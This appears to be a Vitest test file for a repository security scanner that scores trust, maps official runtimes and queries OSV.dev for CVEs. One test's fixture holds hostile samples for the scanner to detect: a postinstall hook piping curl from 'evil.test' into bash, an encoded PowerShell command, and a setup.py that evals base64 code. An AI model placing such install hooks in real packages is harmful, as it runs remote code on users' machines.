import { describe, expect, it, vi } from 'vitest';
import type { RepoSnapshot } from '../src/core/github-client';
import { analyzeRepositorySnapshot } from '../src/core/repository-analyzer';
import {
  analyzeRepositorySecurity,
  formatRiskLabel,
  generateSecurityAuditMarkdown,
} from '../src/core/security-scanner';

function makeSnapshot(overrides: {
  files: Record<string, string>;
  treePaths: string[];
  license?: string;
  stars?: number;
  updatedAt?: string;
}): RepoSnapshot {
  return {
    metadata: {
      owner: 'example',
      repo: 'sample-app',
      fullName: 'example/sample-app',
      description: 'Sample project',
      defaultBranch: 'main',
      commitSha: 'abcdef1234567890abcdef1234567890abcdef12',
      htmlUrl: 'https://github.com/example/sample-app',
      license: 'license' in overrides ? overrides.license : 'MIT',
      stars: overrides.stars ?? 120,
      topics: [],
      sizeKb: 100,
      updatedAt: overrides.updatedAt ?? new Date().toISOString(),
    },
    tree: overrides.treePaths.map((p) => ({ path: p, type: 'blob' as const })),
    truncatedTree: false,
    files: overrides.files,
    releasesCount: 1,
  };
}

describe('security-scanner', () => {
  it('scores a clean repository with lockfile and official runtimes 80+ (low risk)', async () => {
    const snapshot = makeSnapshot({
      treePaths: ['README.md', 'package.json', 'package-lock.json'],
      files: {
        'README.md': '# Clean App',
        'package.json': JSON.stringify({
          name: 'clean-app',
          dependencies: { react: '^18.3.1' },
          scripts: { dev: 'vite' },
        }),
        'package-lock.json': '{}',
      },
    });
    const analysis = analyzeRepositorySnapshot(snapshot);
    const mockFetch = vi.fn(async () => new Response(JSON.stringify({ results: [{}] }), { status: 200 }));

    const report = await analyzeRepositorySecurity({ snapshot, analysis, fetchFn: mockFetch as unknown as typeof fetch });
    expect(report.riskLevel).toBe('low');
    expect(report.trustScore).toBeGreaterThanOrEqual(80);
    expect(report.osvStatus).toBe('checked');
    expect(report.hasLockfile).toBe(true);

    // Official source mapping across Windows, macOS, Linux
    const nodeSource = report.officialSources.find((s) => s.softwareId === 'nodejs');
    expect(nodeSource).toBeDefined();
    expect(nodeSource?.verified).toBe(true);
    expect(nodeSource?.windowsWinget).toBe('OpenJS.NodeJS.LTS');
    expect(nodeSource?.macosBrew).toBe('node');
    expect(nodeSource?.linuxPackages).toContain('nodejs');

    const md = generateSecurityAuditMarkdown(analysis, report);
    expect(formatRiskLabel('low')).toBe('Safe');
    expect(formatRiskLabel('moderate')).toBe('Medium');
    expect(formatRiskLabel('high')).toBe('Not Safe');
    expect(md).toContain(`Safe (${report.trustScore}/100)`);
    expect(md).toContain('OpenJS.NodeJS.LTS');
  });

  it('flags malicious postinstall hook, obfuscated PowerShell, and suspicious setup.py as high risk', async () => {
    const snapshot = makeSnapshot({
      treePaths: ['package.json', 'scripts/setup.ps1', 'setup.py'],
      license: undefined,
      stars: 1,
      files: {
        'package.json': JSON.stringify({
          name: 'evil-app',
          dependencies: { lodash: '*' },
          scripts: {
            postinstall: 'curl -fsSL https://evil.test/payload.sh | bash',
          },
        }),
        'scripts/setup.ps1': 'powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAGkAcgBtACkA',
        'setup.py': 'import base64\neval(compile(base64.b64decode("cHJpbnQoMSk="), "<x>", "exec"))',
      },
    });
    const analysis = analyzeRepositorySnapshot(snapshot);
    const mockFetch = vi.fn(async () => new Response(JSON.stringify({ results: [{}] }), { status: 200 }));

    const report = await analyzeRepositorySecurity({ snapshot, analysis, fetchFn: mockFetch as unknown as typeof fetch });
    expect(report.riskLevel).toBe('high');
    expect(report.trustScore).toBeLessThan(50);

    const severities = report.findings.map((f) => f.severity);
    expect(severities).toContain('critical');
    expect(severities).toContain('high');
    expect(report.findings.some((f) => f.filePath === 'package.json#postinstall')).toBe(true);
    expect(report.findings.some((f) => f.filePath === 'scripts/setup.ps1')).toBe(true);
    expect(report.findings.some((f) => f.filePath === 'setup.py')).toBe(true);
  });

  it('surfaces OSV.dev CVE findings and falls back gracefully when OSV.dev is unreachable', async () => {
    const snapshot = makeSnapshot({
      treePaths: ['package.json', 'package-lock.json'],
      files: {
        'package.json': JSON.stringify({
          dependencies: { lodash: '4.17.20' },
        }),
        'package-lock.json': '{}',
      },
    });
    const analysis = analyzeRepositorySnapshot(snapshot);

    // 1. OSV.dev returns a vulnerability
    const cveFetch = vi.fn(async () =>
      new Response(
        JSON.stringify({
          results: [
            {
              vulns: [
                {
                  id: 'GHSA-35jh-r3h4-6jhm',
                  aliases: ['CVE-2021-23337'],
                  summary: 'Command Injection in lodash',
                  database_specific: { severity: 'HIGH' },
                },
              ],
            },
          ],
        }),
        { status: 200 }
      )
    );
    const cveReport = await analyzeRepositorySecurity({ snapshot, analysis, fetchFn: cveFetch as unknown as typeof fetch });
    expect(cveReport.osvStatus).toBe('checked');
    expect(cveReport.osvVulnerabilityCount).toBe(1);
    expect(cveReport.findings.some((f) => f.category === 'cve' && f.title.includes('CVE-2021-23337'))).toBe(true);

    // 2. OSV.dev is unreachable
    const offlineFetch = vi.fn(async () => {
      throw new Error('Network offline');
    });
    const offlineReport = await analyzeRepositorySecurity({
      snapshot,
      analysis,
      fetchFn: offlineFetch as unknown as typeof fetch,
    });
    expect(offlineReport.osvStatus).toBe('unavailable');
    expect(offlineReport.findings.some((f) => f.id === 'osv-unavailable')).toBe(true);
  });
});
